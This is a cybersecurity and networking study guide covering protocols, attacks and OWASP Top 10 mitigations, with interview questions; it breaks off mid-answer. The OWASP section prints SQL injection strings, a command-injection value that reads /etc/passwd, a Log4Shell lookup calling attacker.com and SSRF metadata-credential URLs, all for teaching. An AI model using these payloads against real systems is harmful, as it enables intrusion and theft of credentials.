# 🔐 Networking & Cybersecurity Fundamentals
### A Deep-Understanding Study Guide for Job-Ready Security Professionals

> **How to use this guide:** Read it like a textbook, not a cheatsheet. Each section builds on the last. Re-read sections weekly, challenge yourself with the interview questions, and trace every concept back to "why does this exist?"

---

## Table of Contents

1. [The Internet From First Principles](#1-the-internet-from-first-principles)
2. [OSI vs TCP/IP Models — Deep Dive](#2-osi-vs-tcpip-models--deep-dive)
3. [What Happens When You Type a URL?](#3-what-happens-when-you-type-a-url)
4. [DNS — The Internet's Phone Book](#4-dns--the-internets-phone-book)
5. [HTTP / HTTPS / TLS — How the Web Talks](#5-http--https--tls--how-the-web-talks)
6. [Firewalls, Proxies, NAT, and VPNs](#6-firewalls-proxies-nat-and-vpns)
7. [Authentication vs Authorization](#7-authentication-vs-authorization)
8. [OWASP Top 10 — Attacker & Defender Perspective](#8-owasp-top-10--attacker--defender-perspective)
9. [Interview Questions — Networking Roles](#9-interview-questions--networking-roles)
10. [Interview Questions — Cybersecurity Analyst Roles](#10-interview-questions--cybersecurity-analyst-roles)
11. [Interview Questions — Penetration Tester Roles](#11-interview-questions--penetration-tester-roles)
12. [Quick Reference Summaries](#12-quick-reference-summaries)

---

## 1. The Internet From First Principles

### What IS a network?

At its core, a network is just two or more devices that can exchange data. Everything else — TCP/IP, DNS, firewalls — is engineering built on top of that simple need.

The challenges that networking protocols solve are:
- **Addressing**: How do we know WHO to send data to?
- **Routing**: How does data FIND its destination across thousands of hops?
- **Reliability**: How do we know data ARRIVED correctly?
- **Security**: How do we ensure nobody TAMPERED with or INTERCEPTED it?

Every protocol you learn exists to solve one of these problems.

### Physical Reality First

Data traveling over the internet is ultimately:
- Electrical signals over copper wire (Ethernet)
- Light pulses over fiber optic cable
- Radio waves over Wi-Fi or cellular

These are all just different ways to encode **binary 1s and 0s**. Networking protocols are the agreements that say "these bits mean this address," "these bits mean this is the start of a message," etc.

### The Packet-Switching Model

Before the internet, phone networks used **circuit switching** — you reserve a dedicated path for your entire call. Wasteful, and a single break kills the connection.

The internet uses **packet switching**:
1. Your data is broken into small chunks called **packets** (typically 1500 bytes max)
2. Each packet is independently routed through the network
3. Packets may take DIFFERENT PATHS to the same destination
4. The destination reassembles them in order

**Security implication:** Because packets travel independently, an attacker anywhere along the path can potentially intercept, read, or modify them. This is why encryption (TLS) exists.

---

## 2. OSI vs TCP/IP Models — Deep Dive

### Why Do Models Exist?

When designing a complex system, you separate concerns into **layers**. Each layer:
- Does one job well
- Talks only to the layers directly above and below it
- Doesn't care HOW the layer below does its job

This is **abstraction** — and it's why you can use Wi-Fi or Ethernet with the same browser. The upper layers don't know or care what the lower ones use.

### The OSI Model (7 Layers)

```
┌─────────────────────────────────────────────────┐
│  Layer 7 │ APPLICATION  │ HTTP, FTP, DNS, SMTP   │
├─────────────────────────────────────────────────┤
│  Layer 6 │ PRESENTATION │ TLS/SSL, encoding       │
├─────────────────────────────────────────────────┤
│  Layer 5 │ SESSION      │ Session management      │
├─────────────────────────────────────────────────┤
│  Layer 4 │ TRANSPORT    │ TCP, UDP                │
├─────────────────────────────────────────────────┤
│  Layer 3 │ NETWORK      │ IP, ICMP, routing       │
├─────────────────────────────────────────────────┤
│  Layer 2 │ DATA LINK    │ Ethernet, MAC, ARP      │
├─────────────────────────────────────────────────┤
│  Layer 1 │ PHYSICAL     │ Cables, radio, signals  │
└─────────────────────────────────────────────────┘
```

**Memory trick:** "All People Seem To Need Data Processing" (bottom-up: Physical, Data Link, Network, Transport, Session, Presentation, Application)

### Each Layer Explained — With Security Context

**Layer 1 – Physical**
- Raw bits on a medium. No addressing, no error correction.
- **Attack surface:** Physical tapping, rogue access points, signal jamming.

**Layer 2 – Data Link**
- Frames data between devices on the SAME network segment.
- Uses **MAC addresses** (hardware addresses burned into NICs).
- ARP (Address Resolution Protocol) maps IP → MAC.
- **Attack surface:** ARP spoofing (poison the ARP cache to intercept traffic), MAC flooding (overwhelm a switch's CAM table), VLAN hopping.

**Layer 3 – Network**
- Routes packets between DIFFERENT networks using **IP addresses**.
- IP addresses are logical (assigned), not physical.
- Routers live here.
- **Attack surface:** IP spoofing, routing protocol attacks (BGP hijacking), ICMP-based attacks (ping flood, Smurf attack).

**Layer 4 – Transport**
- Provides end-to-end communication between processes using **ports**.
- **TCP**: Reliable, ordered, connection-oriented (3-way handshake).
- **UDP**: Unreliable, connectionless, fast (used for DNS, video streaming).
- **Attack surface:** SYN flood (TCP), UDP flood, port scanning, session hijacking.

**Layer 5 – Session**
- Manages and controls connections between applications.
- Often merged with Layer 4 in practice.
- **Attack surface:** Session fixation, session replay attacks.

**Layer 6 – Presentation**
- Data formatting, encoding, compression, encryption.
- TLS terminates here (negotiation + encryption).
- **Attack surface:** SSL stripping, cipher downgrade attacks.

**Layer 7 – Application**
- Protocols that applications use directly: HTTP, DNS, SMTP, FTP.
- **Attack surface:** SQL injection, XSS, command injection, phishing — most application-layer attacks live here.

### The TCP/IP Model (4 Layers)

The real-world model used by the internet:

```
┌───────────────────────────────────────────────┐
│  Application   │ HTTP, DNS, FTP, SMTP          │  (OSI 5,6,7)
├───────────────────────────────────────────────┤
│  Transport     │ TCP, UDP                      │  (OSI 4)
├───────────────────────────────────────────────┤
│  Internet      │ IP, ICMP, ARP                 │  (OSI 3)
├───────────────────────────────────────────────┤
│  Network Access│ Ethernet, Wi-Fi, hardware     │  (OSI 1,2)
└───────────────────────────────────────────────┘
```

### OSI vs TCP/IP — Key Differences

| | OSI | TCP/IP |
|---|---|---|
| Layers | 7 | 4 |
| Purpose | Conceptual model | Practical implementation |
| Used in | Troubleshooting, teaching | Actual internet |
| Flexibility | More granular | Simpler, merged layers |

> **Analyst Tip:** When troubleshooting, use OSI's granularity to isolate WHERE a problem is. "Is this a Layer 2 ARP issue or a Layer 3 routing issue?" When building or configuring, think in TCP/IP terms.

---

## 3. What Happens When You Type a URL?

This is the most important question in networking interviews. Let's trace it fully.

**URL:** `https://www.github.com/login`

### Step 1: URL Parsing (Browser)

The browser parses:
- **Protocol:** `https`
- **Host:** `www.github.com`
- **Path:** `/login`

### Step 2: DNS Resolution (Layer 7 → Layer 3)

The browser needs the IP address for `www.github.com`.

```
Browser Cache → OS Cache → /etc/hosts → Recursive Resolver
    → Root Nameserver → .com TLD Server → github.com Authoritative Server
    → Returns: 140.82.112.4
```

1. Browser checks its **DNS cache**. If found and not expired (TTL), done.
2. OS checks its **DNS cache** and `/etc/hosts`.
3. Query sent to your **recursive resolver** (usually your ISP's or 8.8.8.8).
4. Resolver asks a **root nameserver** (13 root server clusters globally) — "who handles `.com`?"
5. Root says "ask the `.com` TLD server."
6. `.com` TLD server says "ask `github.com`'s nameserver."
7. GitHub's **authoritative nameserver** returns the IP.

**Security implication:** DNS is historically unencrypted — anyone between you and the resolver can see EVERY domain you look up. This is why **DNS over HTTPS (DoH)** and **DNS over TLS (DoT)** exist.

### Step 3: TCP 3-Way Handshake (Layer 4)

Before any HTTP data flows, TCP establishes a connection:

```
Client                          Server
  │──── SYN (seq=x) ──────────────▶│   "I want to connect"
  │◀─── SYN-ACK (seq=y, ack=x+1) ─│   "OK, I'm ready"
  │──── ACK (ack=y+1) ────────────▶│   "Great, let's go"
```

- **SYN** = synchronize sequence numbers
- **ACK** = acknowledge receipt

**Attack:** SYN Flood — attacker sends thousands of SYNs with spoofed source IPs. Server allocates resources waiting for final ACKs that never come. **Mitigation:** SYN cookies.

### Step 4: TLS Handshake (Layer 6)

Because this is HTTPS, a TLS handshake occurs OVER the TCP connection:

```
Client                                    Server
  │──── ClientHello (TLS version, ciphers) ──▶│
  │◀─── ServerHello + Certificate ────────────│
  │     [Client verifies certificate against  │
  │      trusted CA list in OS/browser]        │
  │──── Key Exchange ──────────────────────────▶│
  │◀─── Finished ──────────────────────────────│
  │         [Encrypted tunnel established]      │
```

Key points:
- The server's **SSL/TLS certificate** proves it's really GitHub (signed by a trusted Certificate Authority)
- A **symmetric session key** is negotiated (asymmetric crypto is too slow for bulk data)
- All subsequent HTTP traffic is encrypted

**Attack:** SSL Stripping — attacker downgrades HTTPS to HTTP. **Mitigation:** HSTS (HTTP Strict Transport Security) tells browsers to ALWAYS use HTTPS.

### Step 5: HTTP Request (Layer 7)

```http
GET /login HTTP/1.1
Host: www.github.com
User-Agent: Mozilla/5.0 ...
Accept: text/html
Cookie: _gh_sess=abc123; user_session=xyz789
```

Note the **cookies** — these are how the server knows who you are across requests. Stealing cookies = stealing sessions.

### Step 6: Routing Across the Internet (Layer 3)

Packets travel from your machine → home router → ISP → internet backbone → GitHub's datacenter.

At each hop, a **router** reads the destination IP and forwards it to the next hop. This routing decision is based on **routing tables** maintained by BGP (Border Gateway Protocol).

**Attack:** BGP Hijacking — an attacker announces false routes to redirect traffic through their network. This has happened in real incidents (e.g., traffic to AWS accidentally routed through Russia).

### Step 7: Response

GitHub's server processes the request, checks authentication, generates HTML, and sends it back through the same TCP connection. Your browser renders the page.

---

## 4. DNS — The Internet's Phone Book

### How DNS Works Internally

DNS is a **distributed, hierarchical database**. No single server knows all domain names.

```
                    . (Root)
                   / | \
                 .com .org .net
                  |
               github.com
                  |
           www.github.com → 140.82.112.4
```

### Record Types You Must Know

| Type | Purpose | Example |
|------|---------|---------|
| A | IPv4 address | `github.com → 140.82.112.4` |
| AAAA | IPv6 address | `github.com → 2606:50c0::` |
| CNAME | Alias (canonical name) | `www.github.com → github.com` |
| MX | Mail server | `github.com → aspmx.l.google.com` |
| NS | Nameserver | `github.com → ns1.p16.dynect.net` |
| TXT | Arbitrary text (SPF, DKIM, verification) | `"v=spf1 include:..."` |
| PTR | Reverse DNS (IP → hostname) | `140.82.112.4 → github.com` |
| SOA | Start of Authority (zone metadata) | Serial, refresh, retry times |

### DNS Security Attacks

**DNS Spoofing / Cache Poisoning**
- Attacker injects false DNS records into a resolver's cache
- All users who query that resolver get the fake IP
- Classic attack: Kaminsky attack (2008) — random source ports patched this
- **Mitigation:** DNSSEC (digitally signs DNS records)

**DNS Amplification (DDoS)**
- Attacker sends small DNS queries with spoofed source IP (victim's IP)
- Server sends large responses to victim
- Amplification factor can be 50-100x
- **Mitigation:** Rate limiting, BCP38 (ISPs filter spoofed source IPs)

**DNS Tunneling**
- Exfiltrate data or establish C2 channel through DNS queries
- Data encoded in subdomain names: `aGVsbG8=.evil.com`
- Bypasses many firewalls that allow DNS outbound
- **Detection:** High DNS query volume, long subdomain strings, unusual query types

**DNS Hijacking**
- Attacker modifies DNS settings at router, OS, or registrar level
- All DNS queries redirected to attacker-controlled resolver

### DNSSEC

DNSSEC adds **digital signatures** to DNS records. The chain of trust:
- Root zone signs TLD zones
- TLD zones sign authoritative zones
- Resolvers verify signatures

Limitation: DNSSEC validates authenticity but NOT confidentiality. DNS queries are still visible. Use DoH/DoT for privacy.

---

## 5. HTTP / HTTPS / TLS — How the Web Talks

### HTTP Deep Dive

HTTP is a **stateless, text-based, request-response protocol**.

**Stateless** means every request is independent — the server has no memory of previous requests. This is why **cookies and sessions** exist.

#### HTTP Methods

| Method | Purpose | Idempotent? | Safe? |
|--------|---------|-------------|-------|
| GET | Retrieve resource | Yes | Yes |
| POST | Submit data / create resource | No | No |
| PUT | Replace resource | Yes | No |
| PATCH | Partially update resource | No | No |
| DELETE | Delete resource | Yes | No |
| HEAD | Like GET but no body | Yes | Yes |
| OPTIONS | What methods are allowed? | Yes | Yes |

**Security relevance:** GET requests should NEVER change server state (no side effects). Putting sensitive data in GET params = it ends up in logs, browser history, Referer headers.

#### HTTP Status Codes

| Range | Meaning | Security Notes |
|-------|---------|---------------|
| 2xx | Success | |
| 3xx | Redirect | Open redirects are vulnerabilities |
| 4xx | Client error | 401 = unauthenticated, 403 = unauthorized |
| 5xx | Server error | Stack traces in 500s can leak info |

#### Critical HTTP Headers

**Request Headers:**
```
Host: www.example.com          ← Required in HTTP/1.1; virtual hosting
Cookie: session=abc123         ← Session tokens
Authorization: Bearer <token>  ← API auth
Origin: https://app.com        ← CORS preflight
Referer: https://google.com    ← Previous page (can leak sensitive URLs)
```

**Response Headers (Security-Relevant):**
```
Content-Security-Policy: default-src 'self'   ← Prevents XSS
X-Frame-Options: DENY                          ← Prevents clickjacking
X-Content-Type-Options: nosniff               ← Prevents MIME sniffing
Strict-Transport-Security: max-age=31536000   ← Force HTTPS (HSTS)
Set-Cookie: id=abc; HttpOnly; Secure; SameSite=Strict
Access-Control-Allow-Origin: https://app.com  ← CORS policy
```

### HTTPS = HTTP + TLS

HTTPS is not a different protocol — it's HTTP running inside a TLS encrypted tunnel.

### TLS Deep Dive

**TLS (Transport Layer Security)** — do not call it SSL in interviews (SSL is deprecated and insecure).

Current standard: **TLS 1.3** (released 2018). TLS 1.0 and 1.1 are deprecated.

#### TLS 1.3 Handshake (Simplified)

```
Client                                        Server
  │──── ClientHello ────────────────────────────▶│
  │     (TLS 1.3, supported ciphers,             │
  │      key share, random bytes)                │
  │                                              │
  │◀─── ServerHello + EncryptedExtensions ───────│
  │     + Certificate + CertificateVerify        │
  │     + Finished                               │
  │                                              │
  │──── Finished ────────────────────────────────▶│
  │                                              │
  │◀════════ Encrypted Application Data ════════▶│
```

TLS 1.3 is faster (1-RTT vs 2-RTT for TLS 1.2) and removed weak cipher suites.

#### Certificate Trust Chain

```
Root CA (self-signed, stored in OS/browser)
    └── Intermediate CA (signed by Root)
            └── Server Certificate (signed by Intermediate)
                  (contains: domain, public key, validity, issuer)
```

When your browser connects:
1. Server presents its certificate
2. Browser traces the chain to a trusted Root CA
3. Browser verifies the domain matches the cert (CN or SAN)
4. Browser verifies the cert isn't expired or revoked (CRL/OCSP)

**Attack — Certificate Pinning Bypass:** Mobile apps sometimes "pin" the expected certificate. Attackers use tools like Frida to bypass this for traffic interception.

**Attack — Wildcard Certificate Abuse:** A `*.company.com` cert is valid for ANY subdomain. If an attacker gets a subdomain (e.g., via subdomain takeover), they can present the legit cert.

---

## 6. Firewalls, Proxies, NAT, and VPNs

### Firewalls

A firewall is a network security device that **monitors and controls traffic** based on rules.

#### Types of Firewalls

**1. Packet Filtering (Stateless)**
- Inspects individual packets: source/dest IP, port, protocol
- No memory of previous packets
- Fast, but dumb — can be bypassed by fragmentation attacks
- Example rule: `ALLOW TCP from ANY to 10.0.0.5 port 443`

**2. Stateful Inspection**
- Tracks connection state (TCP 3-way handshake)
- Knows if a packet is part of an ESTABLISHED connection vs NEW
- If you opened a connection outbound, inbound replies are automatically allowed
- Much harder to spoof

**3. Application Layer / Next-Gen Firewalls (NGFW)**
- Inspects Layer 7: can identify apps regardless of port
- Deep Packet Inspection (DPI)
- Can block Tor, BitTorrent, specific HTTP methods, SQL in URLs
- Intrusion Prevention built-in

**4. Web Application Firewall (WAF)**
- Specifically designed to protect web applications
- Understands HTTP: blocks SQLi, XSS, LFI patterns in requests
- Positioned between internet and web server
- Can be bypassed with encoding tricks (URL encoding, case variation)

#### Firewall Rule Logic

```
Rules evaluated TOP to BOTTOM, first match wins
┌────────────────────────────────────────────────┐
│ Rule 1: ALLOW  TCP  ANY    → 10.0.0.5  443     │
│ Rule 2: ALLOW  TCP  ANY    → 10.0.0.5  80      │
│ Rule 3: DENY   ALL  ANY    → ANY       ANY     │ ← Implicit deny
└────────────────────────────────────────────────┘
```

**Implicit deny (default deny):** Everything not explicitly permitted is blocked. This is the correct security posture.

### Proxies

A proxy is an intermediary that sits between a client and server.

#### Forward Proxy
- Client → **Proxy** → Internet
- Client knows about the proxy
- Use cases: caching, content filtering, anonymity
- Security: Can log all user web traffic, bypass restrictions

#### Reverse Proxy
- Internet → **Proxy** → Backend Servers
- Client does NOT know about the backend servers
- Use cases: load balancing, SSL termination, WAF, caching
- Security: Hides backend infrastructure, a single point to enforce TLS

```
         Forward Proxy                    Reverse Proxy
Client → [PROXY] → Server          Client → [PROXY] → Server1
                                                    → Server2
Client controls it                 Server controls it
```

#### Transparent Proxy
- Client doesn't know traffic is being proxied
- ISPs and enterprises use these to intercept traffic
- Security concern: Corporate SSL inspection proxies install a root CA — they can decrypt your HTTPS traffic

### NAT (Network Address Translation)

NAT allows multiple devices with **private IP addresses** to share a single **public IP address**.

**Why it exists:** IPv4 only has ~4.3 billion addresses. Way too few for every device. Private ranges (RFC 1918):
- `10.0.0.0/8`
- `172.16.0.0/12`
- `192.168.0.0/16`

#### How NAT Works

```
Private Network                     Internet
192.168.1.10:50001 ──┐
192.168.1.11:50002 ──┼──▶  [NAT Router]  ──▶  1.2.3.4:50001 → github.com
192.168.1.12:50003 ──┘     Public: 5.6.7.8    1.2.3.4:50002 → google.com
```

The NAT router maintains a **translation table** mapping (private IP: port) → (public IP: port).

**Security implication:** NAT provides a degree of obscurity — external hosts cannot INITIATE connections to private IP devices (no inbound connections without port forwarding). However, NAT is NOT a firewall and should not be relied on for security.

### VPNs (Virtual Private Networks)

A VPN creates an **encrypted tunnel** between two endpoints, making traffic appear to originate from the VPN server's IP.

#### Corporate VPN (Site-to-Site)
```
Office A  ──[Encrypted Tunnel]──  Office B
10.0.1.0/24                       10.0.2.0/24
```
- Connects entire networks
- Remote workers access internal resources securely

#### Remote Access VPN
```
Remote Worker ──[Encrypted Tunnel]──  Company Network
                VPN Server            Internal Apps
```

#### VPN Protocols

| Protocol | Speed | Security | Notes |
|----------|-------|----------|-------|
| OpenVPN | Medium | Strong | Open source, port 1194 UDP |
| WireGuard | Fast | Strong | Modern, minimal codebase |
| IPSec/IKEv2 | Fast | Strong | Native OS support |
| L2TP/IPSec | Medium | Medium | Common but aging |
| PPTP | Fast | **BROKEN** | Never use; DES encryption cracked |

**Security considerations:**
- VPN ≠ anonymity. VPN provider can see all your traffic
- Split tunneling: Only corporate traffic goes through VPN; other traffic goes directly to internet. Risk: malware on the device can reach corporate network
- VPN only encrypts transport; if you connect to a non-HTTPS site through a VPN, the VPN provider can read that traffic

---

## 7. Authentication vs Authorization

These are frequently confused. Get them exactly right.

### Definitions

**Authentication (AuthN):** Verifying **WHO you are**
- Proving identity: "I am Alice"
- Factors: Something you know (password), have (token), are (biometric)

**Authorization (AuthZ):** Determining **WHAT you can do**
- Checking permissions: "Alice can read files but not delete them"
- Happens AFTER authentication

```
AuthN: Are you who you claim to be?
AuthZ: Now that we know who you are, what are you allowed to do?
```

**Real example:** You authenticate to AWS with your IAM credentials, then AWS authorizes whether your account has permission to access S3, EC2, etc.

### Authentication Factors

| Factor | Type | Examples | Weakness |
|--------|------|---------|---------|
| Password/PIN | Knowledge | Something you know | Phishing, brute force, reuse |
| OTP / Hardware token | Possession | Something you have | SIM swapping, theft |
| Biometric | Inherence | Something you are | Can't be changed if compromised |
| Location/behavior | Context | IP, device fingerprint | VPN bypass |

**MFA:** Combining 2+ different factors. SMS OTP is the weakest MFA (vulnerable to SIM swapping). Hardware keys (FIDO2/WebAuthn) are the strongest.

### Common Authentication Attacks

**Credential Stuffing**
- Uses breached username/password lists from other sites
- Works because people reuse passwords
- Example: 2021 – attackers used RockYou2021 list (8 billion passwords)
- **Mitigation:** Password managers, MFA, breach monitoring (Have I Been Pwned API)

**Brute Force / Password Spraying**
- Brute force: Try all combinations for one account → triggers lockout
- Password spraying: Try one common password (Password123!) against MANY accounts → avoids lockout
- **Mitigation:** Account lockout, MFA, strong password policies

**Phishing**
- Trick user into entering credentials on a fake site
- Adversary-in-the-middle phishing (AiTM): Proxy the real site, steal session cookies even if MFA is used
- **Mitigation:** FIDO2 hardware keys (phishing-resistant), security awareness training

### Authorization Models

**DAC (Discretionary Access Control)**
- Resource owner decides who has access
- Example: Unix file permissions
- Risk: Users may grant overly broad access

**MAC (Mandatory Access Control)**
- System enforces access based on classification labels
- Example: Top Secret / Secret / Unclassified in government systems
- Strict, used in high-security environments

**RBAC (Role-Based Access Control)**
- Access based on roles: Admin, Editor, Viewer
- Most common in enterprise systems
- **Principle of least privilege:** Give minimum permissions needed

**ABAC (Attribute-Based Access Control)**
- Fine-grained: decisions based on user attributes, resource attributes, environment
- Example: "Allow access if user.department == resource.department AND time == business_hours"

### JWT (JSON Web Tokens) — Security Deep Dive

JWTs are widely used for stateless authentication.

Structure: `header.payload.signature` (base64-encoded, dot-separated)

```json
// Header
{"alg": "HS256", "typ": "JWT"}

// Payload
{"sub": "user123", "role": "admin", "exp": 1700000000}

// Signature
HMACSHA256(base64(header) + "." + base64(payload), secret)
```

**Critical vulnerability — Algorithm Confusion:**
- Attacker changes `"alg": "HS256"` to `"alg": "none"`
- Some libraries accept tokens with no signature
- **Mitigation:** Always validate algorithm; reject `none`

**RS256 → HS256 confusion attack:**
- If server uses RSA (public/private key) but attacker sets `alg` to HMAC
- Server's PUBLIC key (which the attacker knows) becomes the HMAC secret
- **Mitigation:** Pin the expected algorithm server-side

---

## 8. OWASP Top 10 — Attacker & Defender Perspective

OWASP (Open Web Application Security Project) publishes the most critical web application security risks. This is the bible of web security.

---

### A01: Broken Access Control

**What it is:**
Users can act outside of their intended permissions. The application fails to properly enforce what authenticated users are allowed to do.

**How it works internally:**
Access control is only enforced on the frontend (hidden buttons, disabled fields) but NOT on the backend API. Or, the server checks "is the user logged in?" but not "does THIS user have permission to THIS resource?"

**IDOR (Insecure Direct Object Reference):**
```
GET /api/invoice/1001  → Returns YOUR invoice
GET /api/invoice/1002  → Returns SOMEONE ELSE'S invoice (no auth check!)
```

**Attack scenario:**
1. Attacker logs into an app as a normal user
2. Notices invoice URL: `/invoices?id=10043`
3. Changes ID to `10042`, `10041`... gets other users' invoices
4. Scripts it: downloads ALL invoices

**Privilege escalation:**
```
POST /api/user/update
{"userId": "123", "role": "admin"}  ← Should not be user-controlled!
```

**Mitigation:**
- Enforce access control server-side on EVERY request, without exception
- Use indirect references (UUIDs instead of sequential integers)
- Deny by default
- Log access control failures; alert on patterns
- Unit test access control for every endpoint

---

### A02: Cryptographic Failures

**What it is:**
Data is not properly protected in transit or at rest. Formerly called "Sensitive Data Exposure."

**How it works internally:**
Developers store passwords in plain text or with weak hashing. They transmit sensitive data over HTTP. They use old crypto (MD5, SHA1, DES, RC4).

**Attack scenarios:**

**Password database breach — unsalted MD5:**
```
Database dump: alice@example.com : 5f4dcc3b5aa765d61d8327deb882cf99
Attacker looks up hash in rainbow table → "password"
All accounts instantly compromised.
```

**In-transit:**
```
HTTP login form → Username/password sent in cleartext
Network sniffer (Wireshark) → Trivially captured
```

**Mitigation:**
- Classify data: what's sensitive? Encrypt it at rest.
- Use TLS 1.2+ for ALL data in transit
- Password storage: use **bcrypt**, **scrypt**, or **Argon2** (slow, salted hashes)
- NEVER use MD5 or SHA1 for passwords
- Enable HSTS
- Don't cache sensitive responses (`Cache-Control: no-store`)

---

### A03: Injection

**What it is:**
Untrusted data is sent to an interpreter as part of a command or query.

**SQL Injection — Deep Dive:**

Vulnerable code:
```python
query = "SELECT * FROM users WHERE username = '" + username + "'"
```

Normal input: `alice` → `SELECT * FROM users WHERE username = 'alice'`

Malicious input: `alice' OR '1'='1`
→ `SELECT * FROM users WHERE username = 'alice' OR '1'='1'`
→ Returns ALL users

**Authentication bypass:**
```
username: admin'--
password: anything
```
→ `SELECT * FROM users WHERE username = 'admin'--' AND password = 'anything'`
→ `--` comments out the rest. Logs in as admin with no password check.

**UNION-based data extraction:**
```
' UNION SELECT username, password, null FROM users--
```
Extracts the entire users table.

**Blind SQLi:**
When no output is shown, attacker infers from true/false responses:
```
' AND SUBSTRING(password,1,1)='a'--
```

**Command Injection:**
```python
import os
os.system("ping " + user_input)

# Input: "8.8.8.8; cat /etc/passwd"
# Executes: ping 8.8.8.8; cat /etc/passwd
```

**Mitigation:**
- Use **parameterized queries / prepared statements** (input is NEVER part of the SQL syntax)
```python
cursor.execute("SELECT * FROM users WHERE username = %s", (username,))
```
- Use ORM frameworks
- Input validation and whitelist acceptable characters
- Least privilege database accounts (don't run as DB admin)
- WAF as a secondary layer

---

### A04: Insecure Design

**What it is:**
Security flaws exist in the design/architecture — not just implementation bugs. No amount of good code can fix a bad design.

**Examples:**
- "Forgot password" resets via security questions (guessable)
- Rate limiting not designed into authentication flows
- Business logic allows ordering negative quantities for refunds
- API designed to return full objects when only a few fields are needed

**Mitigation:**
- Threat modeling during design phase
- Secure design patterns (defense in depth)
- Reference architectures for common flows (auth, payments)

---

### A05: Security Misconfiguration

**What it is:**
Insecure default configurations, unnecessary features enabled, verbose error messages, unpatched systems.

**Common examples:**
```
- Default credentials: admin/admin, admin/password
- Directory listing enabled: http://target.com/uploads/ lists all files
- Stack traces exposed in error pages (leaks tech stack, file paths)
- Cloud storage buckets publicly readable (S3, Azure Blob)
- Unnecessary ports/services open
- CORS misconfiguration: Access-Control-Allow-Origin: *
```

**Real-world example:** In 2019, Capital One breach — misconfigured WAF allowed SSRF attack to reach EC2 metadata endpoint and steal IAM credentials.

**Mitigation:**
- Automated configuration scanning (tools: Scout Suite, Prowler for cloud)
- Disable default accounts or change default passwords
- Remove/disable unnecessary features
- Different credentials per environment (dev ≠ prod)
- Minimal error messages to users; detailed logs server-side

---

### A06: Vulnerable and Outdated Components

**What it is:**
Using libraries, frameworks, or other components with known vulnerabilities.

**How it works:**
Your application is only as secure as its weakest dependency. One vulnerable library in a 500-package Node.js project can compromise everything.

**Example:** Log4Shell (CVE-2021-44228)
- Log4j (Java logging library) used in thousands of applications
- Attacker sends: `${jndi:ldap://attacker.com/exploit}` in any logged field (HTTP User-Agent, username, etc.)
- Log4j fetches and executes code from attacker's server
- Remote code execution — one of the worst vulnerabilities in history

**Mitigation:**
- Maintain a Software Bill of Materials (SBOM)
- Automated dependency scanning (Snyk, Dependabot, OWASP Dependency-Check)
- Keep dependencies updated
- Remove unused dependencies
- Subscribe to CVE feeds for your stack

---

### A07: Identification and Authentication Failures

**What it is:**
Weaknesses in authentication mechanisms — weak passwords, missing MFA, broken session management.

**Attack scenarios:**

**Session fixation:**
1. Attacker gets a pre-auth session ID from the site
2. Tricks victim into logging in using that session ID (via URL)
3. After login, attacker's pre-known session ID is now authenticated

**Session token in URL:**
```
http://app.com/account?sessionid=abc123
```
Leaks in: browser history, server logs, Referer headers, shared links

**Brute force — no lockout:**
```python
for password in wordlist:
    login("admin", password)
```

**Mitigation:**
- Invalidate session tokens after login (issue new token)
- Regenerate session on privilege change
- Never put session tokens in URLs
- Implement MFA
- Measure session entropy (≥ 128-bit random tokens)
- Set session timeout and absolute expiry

---

### A08: Software and Data Integrity Failures

**What it is:**
Code and infrastructure that doesn't protect against integrity violations. Includes insecure deserialization and CI/CD pipeline attacks.

**Insecure Deserialization:**
```python
import pickle
data = user_supplied_data
obj = pickle.loads(data)  # Executes arbitrary code if data is malicious!
```

**Supply chain attacks:**
- SolarWinds (2020): Attackers compromised the build pipeline, injecting malicious code into signed software updates
- npm packages: Malicious packages published with typosquatted names (lodahs vs lodash)

**Mitigation:**
- Digital signatures for software updates
- Integrity checks on downloaded packages (hashes)
- Secure CI/CD pipelines (least privilege, no secrets in code)
- Avoid deserializing untrusted data
- If you must deserialize: use safe formats (JSON over pickle)

---

### A09: Security Logging and Monitoring Failures

**What it is:**
Insufficient logging means attackers can operate undetected for months.

**What should be logged:**
- Authentication events (success, failure, lockout)
- Access control failures
- Input validation failures
- Administrative actions
- API errors and unusual patterns

**What attackers exploit:**
- No logging = operate freely
- Poor alerting = weeks before detection
- Log injection: Attacker submits `\n[WARN] Login success for admin` to forge log entries

**Industry fact:** Average breach detection time is ~200+ days. Robust logging with SIEM (Security Information and Event Management) dramatically reduces this.

**Mitigation:**
- Log sufficient context: timestamp, user, IP, action, result
- Ship logs to a separate, write-protected system (attacker who compromises server shouldn't be able to delete logs)
- Set up alerting: 10 failed logins in 60 seconds should page someone
- SIEM tools: Splunk, Elastic SIEM, Microsoft Sentinel

---

### A10: Server-Side Request Forgery (SSRF)

**What it is:**
Attacker makes the server perform requests to an unintended destination — including internal services the attacker can't reach directly.

**How it works:**
```
Application: "Give us a URL and we'll fetch an image/preview"
Attacker: "Fetch http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

`169.254.169.254` is the AWS EC2 metadata endpoint — accessible from EC2 but not the internet. The server fetches it FOR the attacker and returns IAM credentials.

**More SSRF targets:**
```
http://localhost:6379/          → Redis (no auth by default)
http://10.0.0.1/admin           → Internal admin panel
http://169.254.169.254/         → Cloud metadata (AWS, GCP, Azure)
file:///etc/passwd              → Local file read
```

**Blind SSRF:** No response shown, but attacker can detect requests via out-of-band (DNS lookup to attacker-controlled domain).

**Mitigation:**
- Validate and sanitize all user-supplied URLs
- Use allowlists for permitted destinations
- Block requests to private IP ranges (10.x, 172.16.x, 192.168.x, 169.254.x)
- On cloud: use IMDSv2 (requires token in request, harder to exploit)
- Firewall rules preventing outbound connections from web servers

---

## 9. Interview Questions — Networking Roles

---

**Q1: Explain the difference between TCP and UDP, and when you would choose one over the other.**

**Answer:**

TCP (Transmission Control Protocol) is connection-oriented: it establishes a session via 3-way handshake, guarantees ordered delivery, retransmits lost packets, and has flow/congestion control. UDP (User Datagram Protocol) is connectionless — no handshake, no guaranteed delivery, no ordering.

*Choose TCP when:* Data integrity matters more than speed. HTTP, SMTP, FTP, SSH, database connections. You cannot tolerate missing or out-of-order data.

*Choose UDP when:* Speed matters more than perfect reliability. Video streaming (a dropped frame is better than buffering), VoIP, DNS queries, online games, DHCP. These applications either have their own retransmission logic or the data is time-sensitive enough that retransmitting stale data would be worse than dropping it.

*Security angle:* UDP is often exploited for amplification DDoS attacks because you can spoof the source IP (no handshake to verify). DNS, NTP, and SSDP amplification attacks all use UDP.

---

**Q2: You're troubleshooting a situation where a user can ping an IP but can't browse to the website. What's your process?**

**Answer:**

Ping works → Layer 3 (IP) is fine. The issue is at a higher layer or specific to HTTP.

Systematic approach:
